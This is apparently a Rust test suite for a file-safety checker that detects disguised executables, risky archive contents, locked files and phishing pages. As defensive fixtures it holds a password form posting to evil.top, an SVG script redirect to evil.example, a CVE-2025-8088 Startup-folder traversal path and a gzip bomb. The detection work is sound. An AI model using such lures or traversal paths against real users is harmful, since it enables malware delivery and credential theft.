        assert_eq!(
            kind_from_bytes(&zip_with(&[("AndroidManifest.xml", false)])),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(kind_from_bytes(b"hello"), None);
        for (bytes, kind) in [
            (b"!<arch>\ndebian-binary".as_slice(), FileKind::OtherProgram),
            (b"\xed\xab\xee\xdb\x03", FileKind::OtherProgram),
            (b"Cr24\x03\0", FileKind::OtherProgram),
            (b"xar!\0\x1c", FileKind::OtherProgram),
            (b"\xce\xfa\xed\xfe", FileKind::OtherProgram),
            (b"dex\n035\0", FileKind::AndroidApp),
            (b"vhdxfile", FileKind::DiskImage),
            (b"#@~^xx", FileKind::Script),
            (b"BZh91AY", FileKind::Archive),
            (b"\xfd7zXZ\0", FileKind::Archive),
            (b"\x28\xb5\x2f\xfd", FileKind::Archive),
            (br"{\rtf1", FileKind::Document),
        ] {
            assert_eq!(kind_from_bytes(bytes), Some(kind), "{bytes:?}");
        }
    }

    #[test]
    fn a_dot_at_the_end_hides_no_disguise() {
        let disguise = Signal::DisguisedFile {
            shown: FileKind::Pdf,
            real: FileKind::WindowsProgram,
        };
        assert_eq!(signals("invoice.pdf.exe.", b"MZ"), [disguise]);
    }

    #[test]
    fn programs_dressed_as_documents_are_disguised() {
        let disguised = |shown, real| Signal::DisguisedFile { shown, real };
        assert_eq!(
            signals("invoice.pdf", b"MZ\x90\x00"),
            [disguised(FileKind::Pdf, FileKind::WindowsProgram)]
        );
        assert_eq!(
            signals("photo.jpg.exe", b"MZ\x90\x00"),
            [disguised(FileKind::Image, FileKind::WindowsProgram)]
        );
        assert_eq!(
            signals("ឯកសារ.pdf      .scr", b"MZ"),
            [disguised(FileKind::Pdf, FileKind::WindowsProgram)]
        );
        assert_eq!(
            signals("statement.pdf.htm", b"<html><form>"),
            [disguised(FileKind::Pdf, FileKind::WebPage)]
        );
        assert_eq!(
            signals("setup.exe", b"MZ"),
            [Signal::DangerousFile(FileKind::WindowsProgram)]
        );
        assert_eq!(
            signals("login.html", b"<html><form>"),
            [Signal::DangerousFile(FileKind::WebPage)]
        );
        assert_eq!(
            signals("ABA statement.htm", b"<html><form>"),
            [
                Signal::DangerousFile(FileKind::WebPage),
                Signal::BrandClaim("ABA")
            ]
        );
        assert_eq!(kind_from_name("notes.txt"), Some(FileKind::Text));
        for (name, kind) in [
            ("update.msc", FileKind::WindowsProgram),
            ("help.chm", FileKind::WindowsProgram),
            ("Install.appinstaller", FileKind::WindowsProgram),
            ("bank.apkm", FileKind::AndroidApp),
            ("invoice.vhdx", FileKind::DiskImage),
            ("trade.mobileconfig", FileKind::IosProfile),
            ("notes.one", FileKind::Script),
            ("page.mhtml", FileKind::WebPage),
            ("files.cab", FileKind::Archive),
        ] {
            assert_eq!(kind_from_name(name), Some(kind), "{name}");
        }
        assert_eq!(kind_from_bytes(b"ITSF\x03"), Some(FileKind::WindowsProgram));
        assert_eq!(kind_from_bytes(b"MSCF\0\0"), Some(FileKind::Archive));
        assert_eq!(
            signals("Profile.pdf.mobileconfig", b"<?xml version"),
            [disguised(FileKind::Pdf, FileKind::IosProfile)]
        );
        assert_eq!(
            signals("game.apk", b"PK\x03\x04"),
            [Signal::DangerousFile(FileKind::AndroidApp)]
        );
        assert_eq!(
            signals("ABA Mobile.apk", b"PK\x03\x04"),
            [
                Signal::DangerousFile(FileKind::AndroidApp),
                Signal::FakeBankApp("ABA")
            ]
        );
    }

    #[test]
    fn programs_named_like_photos_and_videos_are_disguised() {
        let unread = Content::Unread(Unread::TooBig(20));
        let found = |name: &str| inspect(name, None, unread, Scans::default()).signals;
        for (name, shown) in [
            ("2026_12_23_មីង_ស្រីពៅ_6_សន្លឹក.exe", FileKind::Image),
            ("Wedding 12 photos.apk", FileKind::Image),
            ("IMG_20261223_101500.scr", FileKind::Image),
            ("WhatsApp Image 2026-12-23 at 10.34.12.exe", FileKind::Image),
            ("រូបថតការ.lnk", FileKind::Image),
            ("រូប ៦ សន្លឹក.exe", FileKind::Image),
            ("VID-20261223-WA0001.apk", FileKind::Video),
            ("វីដេអូ.exe", FileKind::Video),
        ] {
            let real = kind_from_name(name).unwrap();
            assert_eq!(
                found(name),
                [Signal::DisguisedFile { shown, real }],
                "{name}"
            );
        }
        for name in [
            "Photo Editor.exe",
            "100 photos editor.apk",
            "Video Downloader.apk",
            "Screenshot Tool 2.exe",
            "រូបិយប័ណ្ណ.apk",
            "setup_2026_12_23.exe",
        ] {
            let real = kind_from_name(name).unwrap();
            assert_eq!(found(name), [Signal::DangerousFile(real)], "{name}");
        }
        assert!(found("6 photos.zip").is_empty());
        assert_eq!(
            found("resize_6_photos.py"),
            [Signal::DangerousFile(FileKind::Script)]
        );
        let zip = zipped(&[("6 photos.exe", b"MZ")]);
        assert_eq!(
            signals("album.zip", &zip),
            [disguised_inside(FileKind::Image, FileKind::WindowsProgram)]
        );
    }

    #[test]
    fn unread_files_fall_back_to_name_and_type() {
        let check = inspect(
            "big.apk",
            None,
            Content::Unread(Unread::TooBig(20)),
            Scans::default(),
        );
        assert_eq!(check.signals, [Signal::DangerousFile(FileKind::AndroidApp)]);
        let Subject::File(info) = check.subject else {
            panic!("expected a file");
        };
        assert_eq!(info.unread, Some(Unread::TooBig(20)));
    }

    #[test]
    fn an_unread_file_cannot_hide_a_dangerous_name_behind_its_type() {
        let unread = Content::Unread(Unread::TooBig(20));
        let manifest = crate::analyzers::inside::tests::manifest("org.example.app", &[]);
        let zip = zipped(&[("AndroidManifest.xml", &manifest)]);
        for (name, warns) in [
            ("ABA Mobile.apk", true),
            ("movie.mp4.apk", true),
            ("setup.exe", true),
            ("holiday.mp4", false),
            ("menu.pdf", false),
        ] {
            for mime in ["video/mp4", "application/pdf", "image/jpeg"] {
                let found = inspect(name, Some(mime), unread, Scans::default()).signals;
                assert_eq!(!found.is_empty(), warns, "{name} as {mime}: {found:?}");
                if name.ends_with(".apk") {
                    assert_eq!(found, signals(name, &zip), "{name} as {mime}");
                }
            }
        }
        let app = Some("application/vnd.android.package-archive");
        let found = inspect("photo.jpg", app, unread, Scans::default()).signals;
        let disguised = Signal::DisguisedFile {
            shown: FileKind::Image,
            real: FileKind::AndroidApp,
        };
        assert_eq!(found, [disguised]);
    }

    #[test]
    fn an_unread_video_named_after_a_site_is_no_program() {
        let unread = Content::Unread(Unread::TooBig(20));
        let found = |name, mime, content| inspect(name, Some(mime), content, Scans::default());
        for name in ["y2mate.com", "Video from youtube.com", "Y2MATE.COM"] {
            for mime in ["video/mp4", "audio/mpeg"] {
                assert_eq!(found(name, mime, unread).signals, [], "{name} as {mime}");
            }
        }
        for (name, mime, content) in [
            ("invoice.pdf.com", "application/pdf", unread),
            ("movie.mp4.com", "video/mp4", unread),
            ("invoice.pdf.com", "video/mp4", unread),
            ("photo.jpg.com", "audio/mpeg", unread),
            ("ABA Mobile.com", "video/mp4", unread),
            ("y2mate.com", "image/jpeg", unread),
            ("y2mate.exe", "video/mp4", unread),
            ("y2mate.apk", "audio/mpeg", unread),
            ("y2mate.com", "video/mp4", Content::Bytes(b"MZ")),
            (
                "y2mate.com",
                "video/mp4",
                Content::Bytes(b"\xb4\x09\xcd\x21"),
            ),
        ] {
            assert_ne!(found(name, mime, content).signals, [], "{name} as {mime}");
        }
    }

    #[test]
    fn reversed_names_are_flagged() {
        let name = "photo\u{202E}gpj.exe";
        assert!(signals(name, b"MZ").contains(&Signal::HiddenFileName));
    }

    #[test]
    fn real_documents_have_no_signals() {
        assert!(signals("report.pdf", b"%PDF-1.4").is_empty());
        assert!(signals("photo.jpg", b"\xff\xd8\xff\xe0").is_empty());
        assert!(signals("notes.docx", &zip_with(&[("[Content_Types].xml", false)])).is_empty());
        assert!(
            signals(
                "photos.zip",
                &zip_with(&[("a.jpg", false), ("b.png", false)])
            )
            .is_empty()
        );
    }

    #[test]
    fn programs_and_passwords_inside_zips_are_flagged() {
        assert_eq!(
            signals(
                "documents.zip",
                &zip_with(&[("readme.txt", false), ("setup.exe", false)])
            ),
            [Signal::ProgramInArchive]
        );
        assert_eq!(
            signals("locked.zip", &zip_with(&[("data.bin", true)])),
            [Signal::LockedArchive]
        );
    }

    #[test]
    fn programs_packed_in_zips_are_unpacked_for_lookups() {
        use crate::analyzers::rar::tests::rar5_with;
        let zip = zipped(&[("readme.txt", b"hi"), ("course.pdf.exe", b"MZ program")]);
        assert_eq!(
            packed_fingerprint(&zip),
            Some((
                "course.pdf.exe".to_owned(),
                scan::fingerprint(b"MZ program"),
                Vec::new()
            ))
        );
        assert_eq!(packed_fingerprint(&zipped(&[("a.jpg", b"x")])), None);
        assert_eq!(
            packed_fingerprint(&zipped(&[("AndroidManifest.xml", b"")])),
            None
        );
        assert_eq!(
            packed_fingerprint(&rar5_with(&[("a.exe", b"MZ", false)])),
            None
        );

        let scans = Scans {
            packed: Some(Packed {
                name: "course.pdf.exe".to_owned(),
                virustotal: Some(VirusTotal::Seen {
                    malicious: 40,
                    engines: 70,
                }),
                malwarebazaar: Some(true),
            }),
            ..Scans::default()
        };
        let check = inspect("course.zip", None, Content::Bytes(&zip), scans);
        assert!(
            check
                .signals
                .contains(&Signal::KnownMalware(Detector::VirusTotal(40)))
        );
        assert!(
            check
                .signals
                .contains(&Signal::KnownMalware(Detector::MalwareBazaar))
        );
    }

    #[test]
    fn programs_and_passwords_inside_rars_are_flagged() {
        use crate::analyzers::rar::tests::{rar4_with, rar5_with};
        let course = "វគ្គសិក្សាសម្រាប់ការប្រឡងឆ្នាំ_២០២៦pdf_.rar";
        assert_eq!(
            signals(course, &rar5_with(&[("វគ្គសិក្សា.pdf.exe", b"MZ", false)])),
            [disguised_inside(FileKind::Pdf, FileKind::WindowsProgram)]
        );
        assert_eq!(
            signals("course.rar", &rar4_with(&[("course.pdf.lnk", b"L")])),
            [disguised_inside(FileKind::Pdf, FileKind::Shortcut)]
        );
        assert_eq!(
            signals("course.rar", &rar5_with(&[("setup.exe", b"MZ", false)])),
            [Signal::ProgramInArchive]
        );
        assert_eq!(
            signals("locked.rar", &rar5_with(&[("data.bin", b"x", true)])),
            [Signal::LockedArchive]
        );
        assert!(signals("photos.rar", &rar5_with(&[("a.jpg", b"x", false)])).is_empty());
    }

    #[test]
    fn web_pages_inside_zips_are_not_programs() {
        assert!(
            signals(
                "export.zip",
                &zip_with(&[("posts.csv", false), ("posts/1.post.html", false)])
            )
            .is_empty()
        );
    }

    #[test]
    fn programs_dressed_as_documents_inside_archives_are_disguised() {
        // The lure in Acronis's August 2026 report on a campaign aimed at Cambodia.
        let notice =
            "Cambodian Government Notice on COVID-19 Prevention and Control (July 7).docx.exe";
        let found = [disguised_inside(
            FileKind::Document,
            FileKind::WindowsProgram,
        )];
        assert_eq!(signals("notice.zip", &zip_with(&[(notice, false)])), found);
        assert_eq!(
            signals("notice.7z", &sevenz_with(&[(notice, b"MZ")])),
            found
        );
        assert!(found[0].is_hard());
    }

    #[test]
    fn ordinary_double_endings_inside_archives_are_not_disguises() {
        for name in ["photo.jpg.html", "server.log.py", "en.txt.js"] {
            let found = signals("project.zip", &zip_with(&[(name, false)]));
            assert!(!found.iter().any(|signal| signal.is_hard()), "{name}");
        }
    }

    #[test]
    fn programs_inside_7z_tar_and_gzip_are_flagged() {
        let files: &[(&str, &[u8])] = &[("readme.txt", b"hi"), ("setup.exe", b"MZ")];
        for (name, bytes) in [
            ("files.7z", sevenz_with(files)),
            ("files.tar", tar_with(files)),
            ("files.tar.gz", gzipped(None, &tar_with(files))),
            ("salary.gz", gzipped(Some("salary.exe"), b"MZ")),
            ("salary.gz", gzipped(None, b"MZ\x90\0")),
        ] {
            assert_eq!(signals(name, &bytes), [Signal::ProgramInArchive], "{name}");
            assert_eq!(unread(name, &bytes), None, "{name}");
        }
    }

    #[test]
    fn harmless_7z_tar_and_gzip_have_no_signals() {
        let files: &[(&str, &[u8])] = &[("a.jpg", b"x"), ("notes.txt", b"hi")];
        for (name, bytes) in [
            ("files.7z", sevenz_with(files)),
            ("files.tar", tar_with(files)),
            ("files.tar.gz", gzipped(None, &tar_with(files))),
            ("notes.txt.gz", gzipped(Some("notes.txt"), b"hi")),
        ] {
            assert_eq!(signals(name, &bytes), [], "{name}");
            assert_eq!(unread(name, &bytes), None, "{name}");
        }
    }

    #[test]
    fn locked_7z_archives_are_flagged() {
        // Made with sevenz-rust2: "salary.exe" with a password, then with its file list locked too.
        let contents = "377abcaf271c0004a4418c691000000000000000690000000000000056cf6884a4eac1cb38133358b30e646b5215c161010406000109100a017023163400070b0100022406f1070122c8ffd552f3ceb57ab4115b8e8e532d5177d515533245b1dc217b6be30c78a7b560eb010001000c020200080a015d9bb08f00000501111700730061006c006100720079002e0065007800650000000000";
        let names_too = "377abcaf271c0004b38d3c8d800000000000000051000000000000002aca3aa2bed4dcf1f2fbd0facdc1eba0e69d065c9b859c11c3bc2d514614d129a0a048d1e0ee98fdc0cb6deb998f48fcaed56f52306f9774615df01c6aadacb10226e88917dce4a81defd9983919b36bb637eecb47e4c37fb8cc4ea16af4bdaafdbdf8f5a64a962b5fee35df47df3705440ded9ceb13ad496d04c6c8b3fe131561cbad9e1706100109700a01b86c971f00070b0100022406f1070122c8ffa53828608804a3c2ae5f78dfa01c03d3c6065404e02aa3139e18daef3bd20b3723030101055d0000800001000c67690a01094206540000";
        assert_eq!(
            signals("salary.7z", &hex::decode(contents).unwrap()),
            [Signal::ProgramInArchive, Signal::LockedArchive]
        );
        assert_eq!(
            signals("salary.7z", &hex::decode(names_too).unwrap()),
            [Signal::LockedArchive]
        );
    }

    #[test]
    fn locked_files_say_they_were_not_read() {
        let zip = zip_with(&[("data.bin", true)]);
        assert_eq!(unread("a.zip", &zip), Some(Unread::Locked));

        let mut office = OLE.to_vec();
        office.resize(600, 0);
        office.extend("EncryptedPackage".encode_utf16().flat_map(u16::to_le_bytes));
        let pdf = b"%PDF-1.7\ntrailer<</Encrypt 5 0 R/Root 1 0 R>>\n%%EOF";
        for (name, bytes) in [("a.docx", office.as_slice()), ("a.pdf", pdf)] {
            assert_eq!(unread(name, bytes), Some(Unread::Locked), "{name}");
            assert_eq!(signals(name, bytes), [Signal::LockedDocument], "{name}");
        }
        assert_eq!(unread("a.pdf", b"%PDF-1.7\n(/Encryption guide)"), None);
    }

    #[test]
    fn saved_emails_are_never_called_checked() {
        let email = b"From: a@example.com\r\nSubject: Bill\r\n\r\nSee the attached file";
        assert_eq!(unread("bill.eml", email), Some(Unread::UnknownType));
        assert_eq!(unread("bill.msg", OLE), Some(Unread::UnknownType));
        assert_eq!(unread("email.txt", email), None);
    }

    #[test]
    fn unknown_types_say_so_unless_they_are_plain_text() {
        assert_eq!(
            unread("a.xyz", b"\x01\x02\0\xff"),
            Some(Unread::UnknownType)
        );
        assert_eq!(unread("notes.xyz", "សួស្តី\r\n hi".as_bytes()), None);
        assert_eq!(unread("a.pdf", b"%PDF-1.7"), None);
    }

    fn info(name: &str, bytes: &[u8]) -> FileInfo {
        match inspect(name, None, Content::Bytes(bytes), Scans::default()).subject {
            Subject::File(file) => *file,
            _ => panic!("expected a file"),
        }
    }

    #[test]
    fn qr_codes_inside_pdfs_are_found_unless_locked() {
        let mut pdf = crate::analyzers::pictures::tests::pdf_with_qr();
        let found = info("a.pdf", &pdf);
        assert_eq!((found.qrs.len(), found.pictures), (1, Pictures::Searched));
        pdf.extend(b"trailer<</Encrypt 5 0 R>>");
        assert_eq!(info("a.pdf", &pdf).pictures, Pictures::None);
    }

    #[test]
    fn a_file_with_nothing_to_unpack_waits_for_no_other() {
        let _all = pictures::room(u64::MAX, &mut Instant::now());
        let reading = std::thread::spawn(|| {
            let page: &[u8] = b"<html>";
            for (name, bytes) in [
                ("a.txt", b"See you at the river".to_vec()),
                (
                    "a.pdf",
                    b"%PDF-1.7\n4 0 obj<<>>stream\nx\nendstream".to_vec(),
                ),
                ("a.zip", zipped(&[("a.html", page), ("a.jpg", b"x")])),
            ] {
                assert_eq!(packed_fingerprint(&bytes), None, "{name}");
                signals(name, &bytes);
            }
        });
        let started = Instant::now();
        while !reading.is_finished() && started.elapsed().as_secs() < 60 {
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        assert!(reading.is_finished());
        reading.join().unwrap();
    }

    #[test]
    fn a_picture_too_big_for_the_photo_check_is_still_searched() {
        let png = khqr_core::to_png(crate::analyzers::khqr::tests::ABA_MERCHANT, 400).unwrap();
        assert!(info("a.png", &png).qrs.is_empty());
        let mut big = png;
        big.resize(BIG_PICTURE_BYTES + 1, 0);
        let found = info("a.png", &big);
        assert_eq!(found.qrs.len(), 1);
        assert_eq!(found.unread, Some(Unread::Part));
    }

    #[test]
    fn big_files_are_read_to_the_end() {
        let padding = vec![b' '; 21 * 1024 * 1024];
        let mut pdf = b"%PDF-1.7\n".to_vec();
        pdf.extend(&padding);
        pdf.extend(b"5 0 obj<</S/Launch/F(a.exe)>>endobj");
        assert!(signals("a.pdf", &pdf).contains(&Signal::PdfLaunch));
        assert_eq!(unread("a.pdf", &pdf), None);

        let mut page = b"<html>".to_vec();
        page.extend(&padding[..3 * 1024 * 1024]);
        page.extend(br#"<form action="https://evil.top/x"><input type="password">"#);
        assert!(signals("a.html", &page).contains(&Signal::SendsToAttacker));
        page.extend(&padding);
        assert_eq!(unread("a.html", &page), Some(Unread::Part));
    }

    #[test]
    fn a_pdf_with_many_parts_is_read_to_the_end() {
        let mut pdf = b"%PDF-1.7\n".to_vec();
        for _ in 0..1_000 {
            pdf.extend(b"4 0 obj<</Length 1>>stream\nx\nendstream endobj\n");
        }
        let mut hidden = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::fast());
        std::io::Write::write_all(&mut hidden, b"<</S/Launch>>").unwrap();
        pdf.extend(b"5 0 obj<</Filter/FlateDecode>>stream\n");
        pdf.extend(hidden.finish().unwrap());
        pdf.extend(b"\nendstream endobj");
        assert_eq!(signals("a.pdf", &pdf), [Signal::PdfLaunch]);
    }

    #[test]
    fn archives_that_could_not_be_looked_through_say_so() {
        let mut huge = zip_with(&[("a.txt", false)]);
        let end = huge.len() - 22;
        huge[end + 10..end + 12].copy_from_slice(&60_000u16.to_le_bytes());
        for (name, bytes) in [
            ("broken.7z", b"7z\xbc\xaf\x27\x1c\0\x04aaaa".to_vec()),
            ("files.cab", b"MSCF\0\0\0\0".to_vec()),
            ("files.bz2", b"BZh91AY".to_vec()),
            ("huge.zip", huge),
        ] {
            assert_eq!(unread(name, &bytes), Some(Unread::Archive), "{name}");
        }
        let many: Vec<(String, bool)> = (0..=MAX_ARCHIVE_ENTRIES)
            .map(|n| (format!("{n}.txt"), false))
            .collect();
        let many: Vec<(&str, bool)> = many.iter().map(|(n, e)| (n.as_str(), *e)).collect();
        assert_eq!(unread("many.zip", &zip_with(&many)), Some(Unread::Part));
        let nested = zip_with(&[("inner.7z", false)]);
        assert_eq!(unread("nested.zip", &nested), Some(Unread::Part));
        assert_eq!(unread("ok.zip", &zip_with(&[("a.txt", false)])), None);
    }

    #[test]
    fn a_gzip_bomb_is_cut_short() {
        let bomb = gzipped(
            None,
            &tar_with(&[("zeros.bin", &vec![0; 80 * 1024 * 1024])]),
        );
        assert!(bomb.len() < 1024 * 1024);
        assert_eq!(unread("files.tar.gz", &bomb), Some(Unread::Part));
    }

    #[test]
    fn cut_or_damaged_archives_never_panic() {
        let files: &[(&str, &[u8])] = &[("setup.exe", b"MZ")];
        let archives = [
            sevenz_with(files),
            gzipped(None, &tar_with(files)),
            tar_with(files)[..1024].to_vec(),
        ];
        for bytes in archives {
            for cut in 0..bytes.len() {
                signals("x.7z", &bytes[..cut]);
                let mut damaged = bytes.clone();
                damaged[cut] ^= 0xff;
                signals("x.7z", &damaged);
            }
        }
    }

    #[test]
    fn drawings_are_judged_by_what_they_do() {
        let svg = |body: &str| format!(r#"<?xml version="1.0"?><svg xmlns="x">{body}</svg>"#);
        let check = |body: &str, mime| {
            let svg = svg(body);
            inspect(
                "a.svg",
                mime,
                Content::Bytes(svg.as_bytes()),
                Scans::default(),
            )
            .signals
        };
        for mime in [None, Some("image/svg+xml")] {
            assert!(check(r#"<path d="M0 0"/>"#, mime).is_empty(), "{mime:?}");
            for body in [
                "<script>location.href='https://evil.example'</script>",
                r#"<foreignObject><form/></foreignObject>"#,
                r#"<image onload="go()"/>"#,
            ] {
                assert_eq!(
                    check(body, mime),
                    [Signal::DangerousFile(FileKind::WebPage)],
                    "{body} {mime:?}"
                );
            }
        }
    }

    #[test]
    fn hidden_letters_in_packed_names_are_flagged() {
        let check = |name: &str| {
            let bytes = zipped(&[(name, b"x")]);
            inspect("a.zip", None, Content::Bytes(&bytes), Scans::default()).signals
        };
        assert!(check("photo\u{202e}gpj.exe").contains(&Signal::HiddenFileName));
        assert!(!check("\u{200f}صورة.jpg").contains(&Signal::HiddenFileName));
    }

    #[test]
    fn two_zips_joined_into_one_are_not_called_checked() {
        let mut joined = zipped(&[("invoice.exe", b"MZ")]);
        joined.extend(zipped(&[("readme.txt", b"hi")]));
        let check =
            |bytes: &[u8]| match inspect("a.zip", None, Content::Bytes(bytes), Scans::default())
                .subject
            {
                Subject::File(file) => file.unread,
                _ => None,
            };
        assert_eq!(check(&joined), Some(Unread::Part));
        assert_eq!(check(&zipped(&[("readme.txt", b"hi")])), None);
    }

    #[test]
    fn installers_named_as_documents_are_disguised() {
        let ole = |class: u8| {
            let mut bytes = OLE.to_vec();
            bytes.resize(2048, 0);
            bytes[0x1e] = 9;
            bytes[0x30] = 1;
            bytes[1024 + 0x50..1024 + 0x60].copy_from_slice(&[
                class, 0x10, 0x0c, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46,
            ]);
            bytes
        };
        assert_eq!(kind_from_bytes(&ole(0x84)), Some(FileKind::WindowsProgram));
        assert_eq!(kind_from_bytes(&ole(0x06)), Some(FileKind::Document));
    }

    #[test]
    fn more_everyday_endings_count_as_a_disguise() {
        for name in [
            "list.ods.exe",
            "scan.tiff.exe",
            "song.flac.scr",
            "photo.jfif.apk",
        ] {
            let signals = inspect(name, None, Content::Bytes(b"x"), Scans::default()).signals;
            assert!(
                matches!(signals[..], [Signal::DisguisedFile { .. }]),
                "{name}: {signals:?}"
            );
        }
    }

    #[test]
    fn archives_that_write_outside_their_folder_are_high_risk() {
        use crate::analyzers::rar::tests::rar5_with_stream;
        // CVE-2025-8088: WinRAR follows the path in a hidden stream's name.
        let stream = r":..\..\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.bat";
        let found = signals("cv.rar", &rar5_with_stream("cv.pdf", stream));
        assert_eq!(found, [Signal::EscapingArchive]);
        assert!(Signal::EscapingArchive.is_hard());
        assert!(signals("a.rar", &rar5_with_stream("cv.pdf", ":Zone.Identifier")).is_empty());

        let climbing = zip_with(&[(r"..\..\Startup\a.lnk", false)]);
        assert!(signals("a.zip", &climbing).contains(&Signal::EscapingArchive));
        let export = zip_with(&[("../images/logo.png", false), ("v1..2/setup.txt", false)]);
        assert!(signals("a.zip", &export).is_empty());
    }

    #[test]
    fn programs_packed_in_7z_are_unpacked_for_lookups() {
        let packed = sevenz_with(&[("readme.txt", b"hi"), ("course.pdf.exe", b"MZ program")]);
        assert_eq!(
            packed_fingerprint(&packed),
            Some((
                "course.pdf.exe".to_owned(),
                scan::fingerprint(b"MZ program"),
                Vec::new()
            ))
        );
        assert_eq!(packed_fingerprint(&sevenz_with(&[("a.jpg", b"x")])), None);
    }

    #[test]
    fn less_known_program_types_are_recognised() {
        for (name, kind) in [
            ("report.pyzw", FileKind::Script),
            ("report.pyz", FileKind::Script),
            ("report.pyw", FileKind::Script),
            ("a.ws", FileKind::Script),
            ("a.sct", FileKind::Script),
            ("a.au3", FileKind::Script),
            ("a.a3x", FileKind::Script),
            ("a.ahk", FileKind::Script),
            ("a.ps1xml", FileKind::Script),
            ("a.terminal", FileKind::Script),
            ("a.workflow", FileKind::Script),
            ("a.msu", FileKind::WindowsProgram),
            ("a.mst", FileKind::WindowsProgram),
            ("a.diagcab", FileKind::WindowsProgram),
            ("a.wll", FileKind::WindowsProgram),
            ("a.accde", FileKind::WindowsProgram),
            ("a.hlp", FileKind::WindowsProgram),
            ("a.jnlp", FileKind::OtherProgram),
            ("a.rpm", FileKind::OtherProgram),
            ("a.appimage", FileKind::OtherProgram),
            ("a.ipa", FileKind::OtherProgram),
            ("a.crx", FileKind::OtherProgram),
            ("a.desktop", FileKind::Shortcut),
            ("a.webloc", FileKind::Shortcut),
            ("a.xht", FileKind::WebPage),
            ("a.udf", FileKind::DiskImage),
            ("Office PC.rdp", FileKind::RemoteDesktop),
        ] {
            assert_eq!(kind_from_name(name), Some(kind), "{name}");
            assert!(kind.is_dangerous(), "{name}");
        }
        // Types Microsoft blocks in Outlook, and others that run or install something.
        for name in [
            "a.vb",
            "a.wsc",
            "a.csh",
            "a.ksh",
            "a.bash",
            "a.zsh",
            "a.pyc",
            "a.psd1",
            "a.psc1",
            "a.cdxml",
            "a.pl",
            "a.bas",
            "a.onepkg",
            "a.applescript",
            "a.ade",
            "a.adp",
            "a.mde",
            "a.xbap",
            "a.xnk",
            "a.shb",
            "a.shs",
            "a.search-ms",
            "a.appcontent-ms",
            "a.theme",
            "a.themepack",
            "a.deskthemepack",
            "a.website",
            "a.ppkg",
            "a.ocx",
            "a.sys",
            "a.drv",
            "a.xpi",
            "a.vsix",
            "a.run",
            "a.mpkg",
            "a.hap",
            "a.flatpakref",
            "a.snap",
            "a.shortcut",
            "a.vmdk",
            "a.vdi",
            "a.nrg",
            "a.xsl",
            "a.xslt",
            "a.inetloc",
            "a.xla",
            "a.xlm",
            "a.ppa",
            "a.sldm",
            "a.odc",
            "a.dqy",
            "a.fxp",
            "a.prg",
            "a.ins",
            "a.isp",
            "a.mda",
            "a.job",
            "a.webpnp",
            "a.msh",
            "a.mof",
            "a.lua",
            "a.swf",
            "a.daa",
            "photo.exe.",
            "photo.exe . ",
            "a.fileloc",
            "a.action",
        ] {
            assert!(kind_from_name(name).is_some_and(is_program), "{name}");
        }
        for name in [
            "a.zst", "a.lz", "a.txz", "a.tbz2", "a.wim", "a.001", "a.r00", "a.z01",
        ] {
            assert_eq!(kind_from_name(name), Some(FileKind::Archive), "{name}");
        }
        for name in ["a.shtm", "a.svgz"] {
            assert_eq!(kind_from_name(name), Some(FileKind::WebPage), "{name}");
        }
        // Access databases are ordinary work files.
        assert_eq!(kind_from_name("stock.mdb"), None);
    }

    #[test]
    fn antivirus_results_become_signals() {
        let scanned = |scans| inspect("file.pdf", None, Content::Bytes(b"%PDF"), scans).signals;
        let seen = |malicious| Scans {
            virustotal: Some(VirusTotal::Seen {
                malicious,
                engines: 70,
            }),
            ..Scans::default()
        };
        assert_eq!(
            scanned(seen(12)),
            [Signal::KnownMalware(Detector::VirusTotal(12))]
        );
        assert_eq!(scanned(seen(1)), [Signal::FlaggedByFewEngines(1)]);
        assert!(scanned(seen(0)).is_empty());
        let clamav = Scans {
            clamav_clean: Some(false),
            ..Scans::default()
        };
        assert_eq!(scanned(clamav), [Signal::KnownMalware(Detector::ClamAv)]);
        let bazaar = Scans {
            malwarebazaar: Some(true),
            ..Scans::default()
        };
        assert_eq!(
            scanned(bazaar),
            [Signal::KnownMalware(Detector::MalwareBazaar)]
        );
    }
}
